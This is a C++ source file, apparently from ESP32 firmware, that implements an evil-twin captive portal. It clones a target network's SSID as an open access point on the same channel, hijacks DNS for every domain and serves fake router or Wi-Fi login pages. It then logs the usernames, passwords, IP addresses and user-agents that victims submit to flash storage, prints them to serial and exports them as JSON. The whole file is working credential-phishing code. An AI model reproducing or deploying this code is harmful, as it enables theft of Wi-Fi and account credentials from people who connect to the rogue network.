#include "portal.h"
#include "config.h"
#include "portal_pages.h"
#include <WiFi.h>
#include <DNSServer.h>
#include <LittleFS.h>
#include <ArduinoJson.h>

static DNSServer s_dns;
static bool      s_on = false;
static const char* s_page = PORTAL_ROUTER;
static String      s_clonedSsid;
static const IPAddress s_ip(192, 168, 4, 1);

// Deferred-start state: the HTTP handler (AsyncTCP task) must not reconfigure the
// softAP or call delay(); it only records the request, and portalTick() (loop
// task) performs the actual portalStart().
static bool    s_pendStart = false;
static String  s_pendSsid, s_pendTmpl;
static uint8_t s_pendCh = 0;

static String htmlEscape(const String& s) {
  String o; o.reserve(s.length() + 8);
  for (size_t i = 0; i < s.length(); i++) {
    char c = s[i];
    if      (c == '&') o += "&amp;";
    else if (c == '<') o += "&lt;";
    else if (c == '>') o += "&gt;";
    else if (c == '"') o += "&quot;";
    else if (c == '\'') o += "&#39;";
    else o += c;
  }
  return o;
}

String portalRenderWifi(const String& ssid) {
  String page = String(PORTAL_WIFI);
  String name = ssid.length() ? htmlEscape(ssid) : String("Wi-Fi");
  page.replace("__SSID__", name);             // appears in <title> and <h2>
  return page;
}

String portalPageRendered() {
  if (s_page == PORTAL_WIFI) return portalRenderWifi(s_clonedSsid);
  return String(s_page);
}

void portalInit() {
  if (!LittleFS.begin(true)) {         // true = format if mount fails
    Serial.println("[portal] LittleFS mount failed");
  }
}

// AsyncTCP-safe entry point: validate cheaply and defer the heavy work.
bool portalRequestStart(const String& ssid, const String& tmpl, uint8_t channel) {
  if (ssid.length() == 0 || ssid.length() > 32) return false;
  s_pendSsid = ssid; s_pendTmpl = tmpl; s_pendCh = channel;
  s_pendStart = true;
  return true;
}

bool portalStart(const String& ssid, const String& tmpl, uint8_t channel) {
  if (ssid.length() == 0 || ssid.length() > 32) return false;
  s_page = (tmpl == "wifi") ? PORTAL_WIFI : PORTAL_ROUTER;
  s_clonedSsid = ssid;

  // Reconfigure the AP as an OPEN network with the chosen (cloned) SSID. A
  // channel is given when cloning a specific AP (evil twin), so the rogue AP
  // sits on the target's channel; 0 keeps the default.
  WiFi.softAPdisconnect(false);
  WiFi.softAPConfig(s_ip, s_ip, IPAddress(255, 255, 255, 0));
  if (channel) WiFi.softAP(ssid.c_str(), nullptr, channel);  // open, on target channel
  else         WiFi.softAP(ssid.c_str());                     // open, default channel
  delay(100);

  s_dns.setErrorReplyCode(DNSReplyCode::NoError);
  s_dns.start(53, "*", s_ip);                // hijack every domain
  s_on = true;
  Serial.printf("[portal] started as \"%s\" (open)\n", ssid.c_str());
  return true;
}

void portalStop() {
  if (!s_on) return;
  s_dns.stop();
  s_on = false;
  // Restore the normal control AP
  WiFi.softAPdisconnect(false);
  WiFi.softAPConfig(s_ip, s_ip, IPAddress(255, 255, 255, 0));
  if (strlen(AP_PASS_DEFAULT) >= 8) WiFi.softAP(AP_SSID_DEFAULT, AP_PASS_DEFAULT, AP_CHANNEL);
  else                              WiFi.softAP(AP_SSID_DEFAULT);
  Serial.println("[portal] stopped, control AP restored");
}

bool portalRunning()        { return s_on; }
void portalTick() {
  if (s_pendStart) { s_pendStart = false; portalStart(s_pendSsid, s_pendTmpl, s_pendCh); }
  if (s_on) s_dns.processNextRequest();
}
const char* portalPageHtml(){ return s_page; }
const char* portalDoneHtml(){ return PORTAL_DONE; }

void portalCapture(const String& ip, const String& user,
                   const String& pass, const String& ua) {
  File f = LittleFS.open(CREDS_FILE, FILE_APPEND);
  if (!f) return;
  // tab-separated: epoch_ms, ip, user, pass, user-agent
  f.printf("%lu\t%s\t%s\t%s\t%s\n", (unsigned long)millis(),
           ip.c_str(), user.c_str(), pass.c_str(), ua.c_str());
  f.close();
  Serial.printf("[portal] captured: %s / %s\n", user.c_str(), pass.c_str());
}

String portalCredsJson() {
  JsonDocument doc;
  JsonArray arr = doc["creds"].to<JsonArray>();
  int count = 0;
  File f = LittleFS.open(CREDS_FILE, FILE_READ);
  if (f) {
    while (f.available()) {
      String line = f.readStringUntil('\n');
      if (line.length() == 0) continue;
      count++;
      int t1 = line.indexOf('\t');
      int t2 = line.indexOf('\t', t1 + 1);
      int t3 = line.indexOf('\t', t2 + 1);
      int t4 = line.indexOf('\t', t3 + 1);
      if (t1 < 0 || t2 < 0 || t3 < 0) continue;
      JsonObject o = arr.add<JsonObject>();
      o["t"]    = line.substring(0, t1);
      o["ip"]   = line.substring(t1 + 1, t2);
      o["user"] = line.substring(t2 + 1, t3);
      o["pass"] = line.substring(t3 + 1, t4 < 0 ? line.length() : t4);
    }
    f.close();
  }
  doc["count"] = count;
  String out; serializeJson(doc, out); return out;
}

void portalClearCreds() { LittleFS.remove(CREDS_FILE); }
